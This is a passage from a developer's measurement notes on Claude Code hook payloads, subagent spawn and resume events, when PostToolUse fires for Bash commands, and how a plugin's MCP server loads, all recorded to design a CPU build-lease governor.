| §1 `tool_name` on an `Agent`-tool spawn is `Agent`, and a `matcher:"Task"` fires for it too | **CONFIRMS** |
| §2 `tool_input` has no depth field; depth is carried as a top-level `agent_id`, absent at depth 0 and naming the *parent* at depth ≥ 1 | **CONFIRMS** |
| §3 `SubagentStart` fires and carries **no** `tool_use_id` — it cannot be correlated to its `PreToolUse` except positionally | **CONFIRMS** |
| §4 `SubagentStop` fires and carries `agent_id`, so release needs no correlation | **CONFIRMS** |
| §10.1 a configured `timeout` is honoured, in seconds | **CONFIRMS** |
| §8/§8.3 path 2 — a `SendMessage` resume raises `PreToolUse` with `tool_input.to` = the agent id, and a second `SubagentStart`, with no `PreToolUse(Agent)` anywhere | **CONFIRMS** |
| §2's sentence that `subagent_type` is **absent** from a nested spawn's `tool_input` | **CONTRADICTS** — see §18.5 |

### 18.3 `PreToolUse` on a subagent spawn — depth 0

Probe A. Captured by all three registrations simultaneously and byte-identical in each; this
is the `matcher:"Agent"` copy.

```json
{"session_id":"749698d7-325b-4454-9d09-e0b4d32e404b","transcript_path":"…","cwd":"/private/tmp/claude-501/-Users-peterho-Repos-claude-governor/8a1d8b20-3634-4420-8c91-f08a631bde9b/scratchpad/surface-2.1.270/A/work","prompt_id":"92c8316d-a1ca-4208-84b5-eb71cadf92e8","permission_mode":"bypassPermissions","effort":{"level":"high"},"hook_event_name":"PreToolUse","tool_name":"Agent","tool_input":{"description":"Count README.md lines","prompt":"Run wc -l < README.md in the current working directory and report only the number.","subagent_type":"general-purpose","run_in_background":false},"tool_use_id":"toolu_017q5Pt13qKFFGqPLe3pQgEf"}
```

`tool_name` is still `Agent`, `tool_input` still has exactly `description`, `prompt`,
`subagent_type`, `run_in_background`, there is still no depth field, and `agent_id` is still
absent at the top level.

**The control that makes this trustworthy, re-run.** In the same session `Bash` (twice),
`Read`, `ToolSearch`, `SendMessage` and `ScheduleWakeup` fired the catch-all and **neither**
matched registration. Each matched registration fired exactly once, at the spawn. From
`index.log`, t relative to `SessionStart`:

```
t=  0.000  sessstart        SessionStart
t=  5.723  pre-AGENTMATCH   PreToolUse   Agent
t=  5.723  pre-any          PreToolUse   Agent
t=  5.723  pre-TASKMATCH    PreToolUse   Agent
t=  5.767  substart         SubagentStart              agent a62fad8018117fb5d
t=  8.392  pre-any          PreToolUse   Bash          agent a62fad8018117fb5d
t=  8.492  post-any         PostToolUse  Bash          agent a62fad8018117fb5d
t=  9.711  substop          SubagentStop               agent a62fad8018117fb5d
t=  9.753  post-any         PostToolUse  Agent
t= 12.264  pre-any          PreToolUse   ToolSearch
t= 14.887  pre-any          PreToolUse   SendMessage   to=a62fad8018117fb5d
t= 14.938  post-any         PostToolUse  SendMessage   resumedAgentId=a62fad8018117fb5d
t= 14.939  substart         SubagentStart              agent a62fad8018117fb5d   ← the resume
t= 18.045  pre-any          PreToolUse   Read          agent a62fad8018117fb5d
t= 19.877  substop          SubagentStop               agent a62fad8018117fb5d
t= 21.424  pre-any          PreToolUse   ScheduleWakeup
t= 23.860  pre-any          PreToolUse   ScheduleWakeup
t= 24.026  pre-any          PreToolUse   Bash                                    ← the control
t= 25.643  sessend          SessionEnd
```

Matchers are therefore still genuinely applied on 2.1.270, and `Task` is still carried as an
alias for the same tool.

### 18.4 `PreToolUse` on a subagent spawn — nested (depth 1)

Probe C. `subagent_stats` reported `max_depth: 2`, `spawned_by_subagents: 1`,
`refused.depth_limit: 0`, so §9 also still holds: the harness does not refuse a nested spawn.

```json
{"session_id":"2a845b48-efec-4a2d-bdd8-6f8842d59af7","transcript_path":"…","cwd":"/private/tmp/claude-501/-Users-peterho-Repos-claude-governor/8a1d8b20-3634-4420-8c91-f08a631bde9b/scratchpad/surface-2.1.270/C/work","prompt_id":"6353352e-35e0-4d7e-a8ec-aab082979832","permission_mode":"bypassPermissions","agent_id":"a2d87c696ee916652","agent_type":"general-purpose","effort":{"level":"high"},"hook_event_name":"PreToolUse","tool_name":"Agent","tool_input":{"description":"Count lines in README.md","prompt":"Run the following shell command in the current working directory: wc -l < README.md\n\nReport back only the resulting number (the line count).","subagent_type":"general-purpose","run_in_background":false},"tool_use_id":"toolu_01MWf5bfYPVWQmcZQpGnsm7H"}
```

The `agent_id` here, `a2d87c696ee916652`, is the agent from probe C's **first**
`SubagentStart`; the agent this call creates is `a75fb1c1107d80b68`. So §2's rule is intact
verbatim: **`agent_id` absent ⇒ the caller is the main session; `agent_id` present ⇒ the caller
is itself a subagent, and the value names the parent.** There is still no `depth` field.

An ordinary tool inside a subagent carries the same marker — here the `Bash` at t=8.392 in
probe A:

```json
{"session_id":"749698d7-325b-4454-9d09-e0b4d32e404b","transcript_path":"…","cwd":"…/A/work","prompt_id":"92c8316d-a1ca-4208-84b5-eb71cadf92e8","permission_mode":"bypassPermissions","agent_id":"a62fad8018117fb5d","agent_type":"general-purpose","effort":{"level":"high"},"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"wc -l < README.md","description":"Count lines in README.md"},"tool_use_id":"toolu_01NLa3C52U42tbYCS9sJHjHq"}
```

### 18.5 CONTRADICTION — `subagent_type` is present on a nested spawn

Section 2 says, of the nested `PreToolUse`, "note that `subagent_type` is **absent** from
`tool_input` here". On 2.1.270 it is **present**: `"subagent_type":"general-purpose"`, in the
payload above.

Both observations are **n = 1** — one nested spawn on 2.1.263, one on 2.1.270 — and the field
is written by the model, not the harness, so this may be prompt variation rather than a
version change. The honest reading is that a nested spawn's `tool_input` **may or may not**
carry `subagent_type`, and that neither run establishes which.

**It is not load-bearing.** Depth comes from the top-level `agent_id`, which §18.4 re-confirms,
and nothing in the gate reads `subagent_type` to decide depth. The reason to record it is that
§2's sentence as written is false for this sample, and a future reader must not build on it.

### 18.6 `SubagentStart` and `SubagentStop`

`SubagentStart`, probe A, the spawn:

```json
{"session_id":"749698d7-325b-4454-9d09-e0b4d32e404b","transcript_path":"…","cwd":"…/A/work","prompt_id":"92c8316d-a1ca-4208-84b5-eb71cadf92e8","agent_id":"a62fad8018117fb5d","agent_type":"general-purpose","hook_event_name":"SubagentStart"}
```

The same fields as §3, no more and no fewer, and **still no `tool_use_id`** — there remains
nothing on the wire that binds a `SubagentStart` to the `PreToolUse` that caused it, only
`session_id` and `prompt_id`, which every spawn in the turn shares. Still no `permission_mode`
and no `effort`, per §11.

The `SubagentStart` raised by the resume at t=14.939 was identical in shape and carried the
same `agent_id`, so §8 holds on 2.1.270: **`SubagentStart` is a start-or-resume signal and
confirm must stay idempotent per `agent_id`.**

`SubagentStop`, probe A, the first one:

```json
{"session_id":"749698d7-325b-4454-9d09-e0b4d32e404b","transcript_path":"…","cwd":"…/A/work","prompt_id":"92c8316d-a1ca-4208-84b5-eb71cadf92e8","permission_mode":"bypassPermissions","agent_id":"a62fad8018117fb5d","agent_type":"general-purpose","effort":{"level":"high"},"hook_event_name":"SubagentStop","stop_hook_active":false,"agent_transcript_path":"/Users/peterho/.claude/projects/…/subagents/agent-a62fad8018117fb5d.jsonl","last_assistant_message":"3","background_tasks":[],"session_crons":[]}
```

The second one, after the resume, again reported the agent as still running in its own
payload, exactly as §8 recorded:

```json
"background_tasks":[{"id":"a62fad8018117fb5d","type":"subagent","status":"running","description":"Count README.md lines","agent_type":"general-purpose"}]
```

`agent_type` was populated on every `SubagentStop` here. The empty-value third state of §4's
GOV-02 addendum and §8.2 did not arise, because no away-summary context fired in these runs —
that is absence of the occasion, not evidence against it.

### 18.7 The `SendMessage` resume — `to` is unchanged, `tool_input` has grown

```json
{"session_id":"749698d7-325b-4454-9d09-e0b4d32e404b","transcript_path":"…","cwd":"…/A/work","prompt_id":"92c8316d-a1ca-4208-84b5-eb71cadf92e8","permission_mode":"bypassPermissions","effort":{"level":"high"},"hook_event_name":"PreToolUse","tool_name":"SendMessage","tool_input":{"to":"a62fad8018117fb5d","summary":"Ask for first line of README.md","message":"Please report the FIRST line of README.md in the current working directory.","type":"message","recipient":"a62fad8018117fb5d","content":"Please report the FIRST line of README.md in the …"},"tool_use_id":"toolu_01TzKBtScduZAudoa7rBKvP1"}
```

`to` is `a62fad8018117fb5d` — seventeen characters, all lowercase hex, the shape §8.3 makes
the gate's discriminator. **Unchanged.** The resume is real: `PostToolUse` reported
`resumedAgentId`, a `SubagentStart` followed 1 ms later, and the resumed agent then ran a
`Read` under its own `agent_id`.

**Two additions, and one of them is a trap.** Relative to §8.3's payload, `tool_input` has
gained:

| Key | Value here | Note |
|---|---|---|
| `type` | `"message"` | new |
| `content` | `"Please report the FIRST line of README.md in the …"` | new, and **truncated** — a clipped copy of `message` ending in a literal `…` |

The `…` above is not this file abbreviating. It is in the bytes the hook received.
`recipient` still duplicates `to`, as in §8.3.

**The gate must keep reading `to`, and must never read `content`.** `content` is lossy by
construction, so anything parsed out of it is parsed out of a string the harness has already
cut. Nothing in the governor reads it today; this is written down so nothing starts to.

`PostToolUse` on `SendMessage` has likewise gained a `pin` object:

```json
"tool_response":{"success":true,"message":"Resuming agent a62fad8","resumedAgentId":"a62fad8018117fb5d","pin":{"id":"a62fad8018117fb5d","name":"a62fad8018117fb5d","ref":"8b5d23"}}
```

`resumedAgentId` — the field §8 and §8.3 use as ground truth — is unchanged.

### 18.8 Timeout — a configured value is still honoured, in seconds

Probe B. One `PreToolUse` hook on `Bash` with `"timeout": 5`, ticking a log once a second and
sleeping 30 s:

```
t5 hook-start 1789307093.343032
t5 tick 1 1789307094.395980
t5 tick 2 1789307095.440873
t5 tick 3 1789307096.510382
t5 tick 4 1789307097.554150        ← last tick; tick 5 would have been ~1789307098.6
```

Killed between 4.2 s and 5.2 s after start. The unit is seconds and the configured value is
enforced to about a second, as §10.1 found for `timeout: 120`. The tool then proceeded
normally — the run returned `hello-timeout-probe` with `duration_ms: 7238` — so a hook killed
at its timeout **fails open**.

The unset-`timeout` ceiling was deliberately not re-derived; §10.1's 150 s finding stands
untested on 2.1.270.

### 18.9 `ScheduleWakeup` — a tool name this file has not recorded

Observation only. Probe A's main session called a tool named `ScheduleWakeup` twice:

```json
{"session_id":"749698d7-325b-4454-9d09-e0b4d32e404b","transcript_path":"…","cwd":"…/A/work","prompt_id":"92c8316d-a1ca-4208-84b5-eb71cadf92e8","permission_mode":"bypassPermissions","effort":{"level":"high"},"hook_event_name":"PreToolUse","tool_name":"ScheduleWakeup","tool_input":{"delaySeconds":60,"reason":"Waiting for subagent's reply about README.md first line before proceeding to step 3","prompt":"Check if the subagent has replied with the first line of README.md; if so proceed to step 3 (run echo control-bash-in-main-session) and reply with both results.","noop":true},"tool_use_id":"toolu_01FunwXBzRcSPnnKaCxWMv4E"}
```

It matched the catch-all and matched neither `Agent` nor `Task`, it carried no `agent_id`, and
`subagent_stats.spawned` stayed at 1 across the whole run. **It spawns nothing and it is not a
gate concern.** It is recorded because a catch-all registration will now see it, and because
§8.3's table enumerates spawn paths by what raises a `PreToolUse` — this raises one and belongs
to none of them.

### 18.10 Still unmeasured

Named rather than inferred, because a gap filled by inference is how §8.1 and §8.2 went wrong:

- The **unset-`timeout` ceiling**. §10.1 probed 150 s on 2.1.263 and found no cut; nothing was
  probed here.
- **§10.2 — a decision emitted after a long wait**, and the `permissionDecision: "deny"`
  output contract with it. No deny was emitted in any probe.
- **FIFO correlation under fan-out** (§7). Every spawn here was singular; `PreToolUse` and
  `SubagentStart` interleaved at +44 ms and +45 ms, which is consistent with §7 but is not a
  burst.
- **Background spawns.** Every spawn measured was foreground (`requested.background: 0`), so
  the `async_launched` shape of §6 and §17.4 was not re-observed.
- **The `Skill` path** (§8.3 path 3).
- **The away-summary path** (§8.3 path 4) and the empty-`agent_type` discriminator of §8.2.
- **Whether `permission_denials` still spells the tool `Task`** (§1's second payload). No probe
  produced a denial.
- **Interactive, non-headless sessions.** All three probes were `claude -p`.
- **End to end against a running daemon** (§8.4). These probes captured payloads; no lease was
  taken.
- **Linux.** Every measurement in this section is macOS.

---

## 19. `PostToolUse` on `Bash` — the release signal, and the three ways it lies

GOV-15 points the gate at `Bash`, and a lease needs something to return it. `SubagentStop`
does that job for an agent; for a `Bash` call the only candidate is `PostToolUse`, and §6
recorded it **only for the `Agent` tool**. §8.2's event listing shows it firing for `Bash`,
which is where the assumption that it is a usable release signal came from. It was never
measured, and it does not survive being measured.

**The headline: `PostToolUse` is wrong in both directions.** It is *absent* when a command
fails, and it is *present while the command is still running* when a command is backgrounded
or times out. A release path built on it alone both leaks leases and returns them early.

### 19.0 Provenance

| | |
|---|---|
| Claude Code | **2.1.270** — the same build §18 was measured against |
| Host | macOS 25.4.0, darwin/arm64, 8 logical cores |
| Date | 2026-09-14 |
| Model | `sonnet`, `claude -p`, `--setting-sources ""`, `--permission-mode bypassPermissions` |

### 19.1 Method

The §0 capture hook, unchanged. Four probes, each a separate headless `claude -p` in a
throwaway directory with its own `settings.json`, registering a catch-all `PreToolUse` and a
catch-all `PostToolUse` (probe H registers all eight events).

| Probe | Question | Shape |
|---|---|---|
| D | does `PostToolUse` correlate, and what does a background launch look like | foreground `echo`, a `run_in_background` command, a command exiting 7 |
| E | does an error exit suppress `PostToolUse` | `exit 7`, `grep` with no match, two successful `echo`s — the model ran the whole sequence **twice**, so every row below is n=2 |
| F | is a **failing build** the same shape as a failing `exit` | `go build ./...` against a module that genuinely does not compile, `exit 1`, a missing binary, a stderr-plus-exit-3 |
| H | does a background task's **completion** raise anything | a `run_in_background` command that finishes 8 s in, while the session stays alive for 21 s |

Probe F's module is three lines and does not compile:

```go
package main

func main() {
	var x int = "this does not compile"
}
```

### 19.2 The five answers

| Case | `PostToolUse`? | Fires at | Command still running when it fires? |
|---|---|---|---|
| success | **yes** | completion | no |
| non-zero exit the harness *interprets* — `grep`, no match | **yes** | completion | no |
| error exit — `exit 7`, `exit 1`, failed `go build`, missing binary | **NO** | — | no |
| `run_in_background: true` | **yes** | **+46 ms / +111 ms** | **YES** |
| `timeout` exceeded | **yes** | at the timeout | **YES** — backgrounded, not killed |
| a background task **completing** | **no event of any kind** | — | — |

Five consequences, in the order they bite.

1. **`tool_use_id` matches, exactly.** Every `PostToolUse` observed carried the same
   `tool_use_id` as its `PreToolUse`. A `Bash` lease therefore needs **no FIFO correlation** —
   unlike a subagent lease, whose `SubagentStart` carries no `tool_use_id` at all (§3, §7).
   This is the one part of the release story that is simpler than the agent case.

2. **A failing command raises no `PostToolUse`.** Four failures in probe F, all four silent;
   probe E's `exit 7` silent in both of its two rounds. This is not "non-zero exit" — probe E's
   `grep` with no match exits 1 and *does* get a `PostToolUse`, carrying
   `"returnCodeInterpretation": "No matches found"`. The harness distinguishes a result it can
   interpret from a tool *error*, and only the former raises the event. **A build that fails to
   compile takes the silent path**, which is the normal state of a build under development.

3. **A backgrounded command's `PostToolUse` is a launch receipt, not a completion.** It arrives
   in tens of milliseconds with empty `stdout` and a `backgroundTaskId`. This is the same
   `async_launched` shape §6 records for a background `Agent` spawn. GOV-14 found the same fact
   from the transcript side and `tools/bashcorpus` already refuses to cost-label these calls;
   §19 confirms it from the hook side and supplies the discriminator.

4. **A timed-out command is backgrounded, not killed** — and this is the finding that would
   have been missed. The `tool_response` carries `timedOutAfterMs` *and* a `backgroundTaskId`.
   The command keeps burning CPU after the harness has stopped waiting for it, so the event
   that looks most like "this build is over" is emitted at precisely the moment the governor
   most needs the lease held.

5. **Nothing at all marks a background task finishing.** Probe H's background command started
   at +3.876 s and ended near +11.9 s; the session ran to +21.1 s emitting six further hook
   events, and none of them was about it. For a backgrounded or timed-out command there is
   **no release event, ever**.

### 19.3 The discriminator

`tool_response.backgroundTaskId` is the field that separates a completion from a launch
receipt, and it is present in both of the still-running cases and absent in both of the
finished ones. That makes the release rule expressible without guessing:

```
release on PostToolUse  IFF  tool_response.backgroundTaskId is absent
```

`timedOutAfterMs` is additional evidence of the same condition and is not needed for the
decision — a timed-out command always carries `backgroundTaskId` too.

### 19.4 The payloads

A background launch, `PreToolUse` then `PostToolUse` +111 ms apart, one `tool_use_id`:

```json
{"session_id":"82039273-34d1-44bd-8a1f-1e88998da05d","transcript_path":"…","cwd":"…/probeD/work","prompt_id":"e07fba48-e4f6-4c33-a648-e755a9fb53b2","permission_mode":"bypassPermissions","effort":{"level":"high"},"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"sleep 20; echo probe-background-done","description":"Sleep then print background probe message","run_in_background":true},"tool_use_id":"toolu_012UtCijDKpJyPwdzRsfEPkF"}
{"session_id":"82039273-34d1-44bd-8a1f-1e88998da05d","transcript_path":"…","cwd":"…/probeD/work","prompt_id":"e07fba48-e4f6-4c33-a648-e755a9fb53b2","permission_mode":"bypassPermissions","effort":{"level":"high"},"hook_event_name":"PostToolUse","tool_name":"Bash","tool_input":{"command":"sleep 20; echo probe-background-done","description":"Sleep then print background probe message","run_in_background":true},"tool_response":{"stdout":"","stderr":"","interrupted":false,"isImage":false,"noOutputExpected":false,"backgroundTaskId":"b1giufa5c"},"tool_use_id":"toolu_012UtCijDKpJyPwdzRsfEPkF","duration_ms":3}
```

A timeout — note `timedOutAfterMs` beside `backgroundTaskId`, and `duration_ms` of 5050
against a command that had 25 s left to run:

```json
{"session_id":"b55bcb86-77e3-48ee-9edb-5227cef7c389","transcript_path":"…","cwd":"…/probeG/work","prompt_id":"ae46f19d-0da1-48ac-8f17-b23b8cedeba3","permission_mode":"bypassPermissions","effort":{"level":"high"},"hook_event_name":"PostToolUse","tool_name":"Bash","tool_input":{"command":"python3 -c 'import time; time.sleep(30); print(\"never-reached\")'","timeout":5000,"description":"Sleep 30s to test timeout cutoff at 5s"},"tool_response":{"stdout":"","stderr":"","interrupted":false,"isImage":false,"noOutputExpected":false,"backgroundTaskId":"bh2slj2d5","timedOutAfterMs":5000},"tool_use_id":"toolu_01R3hnFMR3AvPy58WMnFvynT","duration_ms":5050}
```

The failing build — this `PreToolUse` has no `PostToolUse` anywhere in the probe's output:

```json
{"session_id":"2b81ae88-75bb-4908-bf7b-f79dc17931b8","transcript_path":"…","cwd":"…/probeF/work","prompt_id":"c11cb4bf-18f0-417e-9519-09874d3d5c97","permission_mode":"bypassPermissions","effort":{"level":"high"},"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"go build ./...","description":"Build all Go packages"},"tool_use_id":"toolu_01GFrkqdH5NobRoVctd7pThy"}
```

Probe F's event log in full, which is the clearest statement of finding 2 — five `PreToolUse`,
one `PostToolUse`:

```
+  0.000 pre  cmd='go build ./...'                      (module does not compile)
+  1.527 pre  cmd="sh -c 'exit 1'"
+  2.742 pre  cmd='nosuchcommand-xyz'
+  4.112 pre  cmd="sh -c 'echo to-stderr >&2; exit 3'"
+  5.345 pre  cmd='echo last-step'
+  5.395 POST cmd='echo last-step'
```

And probe H's, for finding 5 — the background task ends near +11.9 s and nothing says so:

```
+  0.000 SessionStart
+  3.876 PreToolUse    bg=True   sleep 8
+  3.987 PostToolUse   bg=True   backgroundTaskId=br2vagw1q     <- launch receipt
+  5.405 PreToolUse    tick1                     ~+11.9  background task actually ends
+  9.509 PostToolUse   tick1                             (no event)
+ 10.676 PreToolUse    tick2
+ 14.762 PostToolUse   tick2
+ 16.301 PreToolUse    tick3
+ 20.384 PostToolUse   tick3
+ 21.073 Stop
+ 21.124 SessionEnd
```

### 19.5 Consequences folded into design.md

- §4.3 gains a `Bash` lease lifecycle: `PreToolUse` acquires, `PostToolUse` **without** a
  `backgroundTaskId` releases, and the reaper is the only other way a `Bash` lease ever comes
  back. There is no confirm step, because there is no second event to confirm against.
- Invariant 2 — "assume the stop hooks never fire; leaks are the default outcome" — stops being
  a defensive posture and becomes a **measured fact** for this tool. The reaper is not a
  backstop on the `Bash` path; for failed, backgrounded and timed-out commands it is the
  primary mechanism.
- The tentative TTL of 30 s is **too short by a factor that was measured, not guessed**: over
  the corpus of 20,614 `Bash` calls, 17.9% of gated foreground commands run longer than 30 s.
  See design.md §5.6.

### 19.6 Still unmeasured

- **A user denying the permission prompt.** Every probe ran `bypassPermissions`. A `PreToolUse`
  that is followed by a denial presumably raises no `PostToolUse`, which is another leak path,
  but it was not observed.
- **An interrupted command** (`interrupted: true` appears in every `tool_response` as `false`;
  no probe produced a true).
- **Whether the `backgroundTaskId` discriminator holds for tools other than `Bash`.** Only
  `Bash` was probed here.
- **Interactive, non-headless sessions**, and **Linux** — as everywhere else in this file.

---

## 20. A skills-dir plugin's `.mcp.json` — does the advisory channel have a way in?

GOV-16 ships `governor mcp`, and clause 1 says "`.mcp.json` in the plugin starts it".
design.md §9 had deliberately not written that file yet, and §15.5 did not cover it: §15
measured that `~/.claude/skills/<name>/` auto-loads and that its `hooks/hooks.json` fires,
but a **plugin's MCP registration is a different component of a plugin than its hooks**, and
nothing here had seen one load. `claude plugin init --with` listing `mcp` among the
components (§15.4) is documentation, not a measurement on this machine.

It works, and the whole handshake is below.

### 20.0 Provenance

| | |
|---|---|
| Claude Code | **2.1.273** — newer than the 2.1.270 §18 and §19 were measured against |
| Host | macOS 25.4.0, darwin/arm64, 8 logical cores |
| Date | 2026-09-16 |
| Model | default, `claude -p`, `--allowedTools <the one tool>` |

### 20.1 Method

A throwaway skills-dir plugin, the same shape §15 used, carrying **no hooks at all** — only
the plugin manifest and an `.mcp.json`:

```
~/.claude/skills/gov-mcp-probe/
├── .claude-plugin/plugin.json
├── .mcp.json
└── server.py
```

```jsonc
// .mcp.json, verbatim
{"mcpServers":{"govprobe":{"command":"python3",
  "args":["${CLAUDE_PLUGIN_ROOT}/server.py"],
  "env":{"GOV_PROBE_LOG":"<scratchpad>/probe.log"}}}}
```

`server.py` is a transcript recorder: it appends every line it receives to the log and
answers `initialize`, `tools/list` and `tools/call` minimally, exposing one tool
`probe_ping` that returns the text `pong`. Python rather than Go deliberately — the question
is what the *harness* does, and a probe that has to be compiled first is a probe that gets
run less.

Three observations: `claude plugin list`, `claude mcp list` (which performs a health check,
and so a full handshake), and a headless `claude -p` told to call the tool.

The whole probe was then repeated against the **real** artefacts — the `.mcp.json` that
`governor install` generates, verbatim including its `${CLAUDE_PLUGIN_ROOT}` reference, and
the compiled `governor mcp` binary — in a second throwaway plugin. That run is what §20.5
records, and it confirmed that `${CLAUDE_PLUGIN_ROOT}` expands in the `command` field as
well as in `args`. Both probe plugins were removed afterwards.

### 20.2 The five answers

1. **A skills-dir plugin's root `.mcp.json` is loaded.** No `settings.json` entry, no
   `installed_plugins.json` entry, no hooks in the plugin at all:

   ```
   ❯ gov-mcp-probe@skills-dir
     Version: 0.0.1
     Scope: user
     Path: ~/.claude/skills/gov-mcp-probe
     Status: ✔ loaded
   ```

2. **The server connects, and is named `plugin:<plugin>:<server>`.** From `claude mcp list`:

   ```
   plugin:gov-mcp-probe:govprobe: python3 /Users/peterho/.claude/skills/gov-mcp-probe/server.py - ✔ Connected
   ```

3. **`${CLAUDE_PLUGIN_ROOT}` and `${CLAUDE_PLUGIN_DATA}` expand**, in `args` and in the
   process environment respectively — the same expansion §15.2 measured for hook command
   strings, now confirmed for an MCP server's argv. The server was launched with
   `CLAUDE_PLUGIN_ROOT=/Users/peterho/.claude/skills/gov-mcp-probe` and
   `CLAUDE_PLUGIN_DATA=/Users/peterho/.claude/plugins/data/gov-mcp-probe-skills-dir`, and
   `cwd` set to the directory the session was started in, **not** to the plugin root.

4. **The in-session tool name separates with UNDERSCORES, not the colons `claude mcp list`
   prints.** This cost a probe run and is the trap of this section. The listing says
   `plugin:gov-mcp-probe:govprobe`, but the name a session knows is:

   ```
   mcp__plugin_gov-mcp-probe_govprobe__probe_ping
   ```

   `--allowedTools "mcp__plugin:gov-mcp-probe:govprobe__probe_ping"` does not match, and the
   failure is not an error — the model simply reports it lacks permission, which reads
   exactly like a server that failed to load. The general form is
   `mcp__plugin_<plugin>_<server>__<tool>`.

   **The prefix is added to the tool's own name, not substituted for it**, which is worth
   stating because the obvious reading is wrong and it cost a second probe run. §20.5 below
   has the shipped plugin's real name, measured rather than composed by hand.

5. **A session calls it and gets the answer back.** The `-p` run replied `pong`, and the
   server's log carries the call.

### 20.3 The handshake, verbatim

Every line the harness sent, from the log. This is what `governor mcp` has to answer:

```jsonc
// -> initialize
{"method":"initialize","params":{"protocolVersion":"2025-11-25",
 "capabilities":{"roots":{"listChanged":true},"elicitation":{}},
 "clientInfo":{"name":"claude-code","title":"Claude Code","version":"2.1.273",
 "description":"Anthropic's agentic coding tool","websiteUrl":"https://claude.com/claude-code"}},
 "jsonrpc":"2.0","id":0}
// -> notifications/initialized          (no id: a notification, and it MUST NOT be answered)
{"jsonrpc":"2.0","method":"notifications/initialized"}
// -> tools/list
{"method":"tools/list","jsonrpc":"2.0","id":1}
// -> tools/call
{"method":"tools/call","params":{"name":"probe_ping","arguments":{"why":"GOV-16 surface probe"},
 "_meta":{"claudecode/toolUseId":"toolu_01J9VjzacrYT84p2GDiEL58V","progressToken":2}},
 "jsonrpc":"2.0","id":2}
```

Three details in that transcript that a server written from the specification alone would
get wrong or miss:

- **`protocolVersion` is `2025-11-25`.** The probe echoed back whatever it was sent and the
  handshake succeeded; a server that asserts a different version was not tested here.
- **`notifications/initialized` has no `id`.** Replying to it is a protocol error, so the
  server's dispatch has to discriminate on the *absence of `id`*, not on the method name.
- **`_meta` carries `claudecode/toolUseId`** — the same `tool_use_id` shape the hook payloads
  carry (§1). The advisory channel therefore *could* correlate an ask with the `PreToolUse`
  that follows it. GOV-16 does not use it, and it is recorded here because the next story
  that wants to would otherwise have to re-measure it.

### 20.4 The server is started at session start, not on first use

The probe's log shows a fresh `START` line for every `claude -p` invocation, including the
one whose prompt failed before any tool was called, and one for `claude mcp list`'s health
check. **There is no lazy start**: every session pays this process's startup cost whether or
not the tool is ever called.

That is the measurement behind GOV-16's last trap — a stdio MCP server is a descendant of the
session process and is therefore inside `claude_cpu`, unlike the HTTP and native-host servers
of phase-0-findings.md §5. It is also the argument for the server being the same static Go
binary as everything else rather than a script: the cost is paid per session, unconditionally,
on a machine that runs five or six of them.

### 20.5 The shipped tool's real name — measured, and it stutters

Predicting this name from the form in §20.2 gets it wrong, and the failure mode is the one
above: a denied permission that reads like a broken server. So it was measured, against the
real `governor mcp` binary registered by the real `.mcp.json` that `governor install`
generates, in a headless session that called it and got its answer back:

```
mcp__plugin_gov-mcp-verify_governor__governor__request_build
                                  ^^^^^^^^^^^^^^^^^^^^^^^^^^ the tool's own name, whole
           ^^^^^^^^^^^^^^^ ^^^^^^^^ plugin, then server key
```

**The harness prefixes; it does not replace.** The tool advertises itself over MCP as
`governor__request_build` (design.md §8 specifies that name), the plugin is
`claude-governor` and the server key is `governor`, so the name a session actually sees on
the shipped plugin is:

```
mcp__plugin_claude-governor_governor__governor__request_build
```

`governor` three times. That is ugly and it is nonetheless the measured string — anything
that allowlists the tool, or names it to the model in prose, must use it verbatim. Dropping
the `governor__` prefix from the tool's own name would shorten it to
`mcp__plugin_claude-governor_governor__request_build`, which is a change to the interface
GOV-16 specifies and is deliberately not made here.

### 20.6 Consequences folded into design.md

- §9's "`.mcp.json` is not written yet" note is retired: the file is written by `governor
  install`, and §13.3 gains a row for it.
- §8 records the tool's name as a session sees it, from §20.5 above.

### 20.7 Still unmeasured

- **Whether a `.mcp.json` server is picked up by a session already running.** §15.5 records
  the same open question for hooks; `install` makes the same claim for both, which is the
  safe one.
- **What the harness does with a server that fails to start, or that answers `initialize`
  with a protocol version it did not offer.** The probe always answered, and always echoed.
- ~~**Whether `_meta.claudecode/toolUseId` is present on every `tools/call`** or only on some.
  One call was observed.~~ Present on all five calls §20.8 observed, from the main thread and
  from a subagent, and equal each time to that call's `PreToolUse` `tool_use_id`. Still five
  calls, not a guarantee.
- **Linux**, as everywhere else in this file. That includes §20.8's session registry.

### 20.8 Which session is asking — measured for GOV-B79

`governor mcp` asked the daemon with no session, because §20.1 found nothing in its
environment that named one. That made the advice disagree with the gate for a session already
holding a build (design.md §6.1b). This section measures the routes by which the server can
name its session.

**Provenance.** Claude Code **2.1.333**, macOS 25.4.0 darwin/arm64, 2026-12-03. There are two
sources:
- a live interactive session (this story's own session, running since 2026-11-30 and `/clear`ed
  since);
- two headless `claude -p` runs with a throwaway probe plugin loaded by `--plugin-dir`. Its
  `.mcp.json` and Python stdio server are the same shape as §20.1's. On every message, the
  server logged its PID, `getppid()`, `CLAUDE_CODE_SESSION_ID`, the registry entry
  `~/.claude/sessions/<ppid>.json`, and the call's `_meta`. A `PreToolUse` hook matching the
  probe tool, passed with `--settings`, logged each payload. Nothing was installed. The probe
  lived in the session scratchpad.

**1. The server is a direct child of the session's `claude` process.** Every call in both runs
came from one server process whose `getppid()` had a registry entry, and that entry's
`sessionId` was the run's `session_id` (from `--output-format json`, and on every hook
payload). The live session shows the same parentage in `ps`: claude 93687 → `governor mcp`
93853. Headless `-p` writes a registry entry too (`kind` reads `interactive`).

**2. A subagent's call reaches the same server.** The second run's subagent called the probe
tool. The call arrived at the same PID (54814) with the same parent, so the registry named the
**parent** session, `79b72dac`. The subagent's own `PreToolUse` carried that same `session_id`,
plus its `agent_id` (`ae08d17f…`). That is the session the gate keys a subagent's build to (§2,
GOV-B35), so the two agree.

```jsonc
// probe log, run 2 (abridged)
{"ev":"call","args":{"who":"subagent"},  "pid":54814,"ppid":54802,"registry":{"sessionId":"79b72dac-…"},
 "meta":{"claudecode/toolUseId":"toolu_01U86YS6MdkoGAyYmRorqsp6"}}
{"ev":"call","args":{"who":"main-after"},"pid":54814,"ppid":54802,"registry":{"sessionId":"79b72dac-…"},
 "meta":{"claudecode/toolUseId":"toolu_019BFQwqMHVL2cNBsMSyaf5G"}}
// PreToolUse payloads for the same two calls
{"session_id":"79b72dac-…","agent_id":"ae08d17fb1bebd9c5","agent_type":"general-purpose","tool_use_id":"toolu_01U86YS6MdkoGAyYmRorqsp6"}
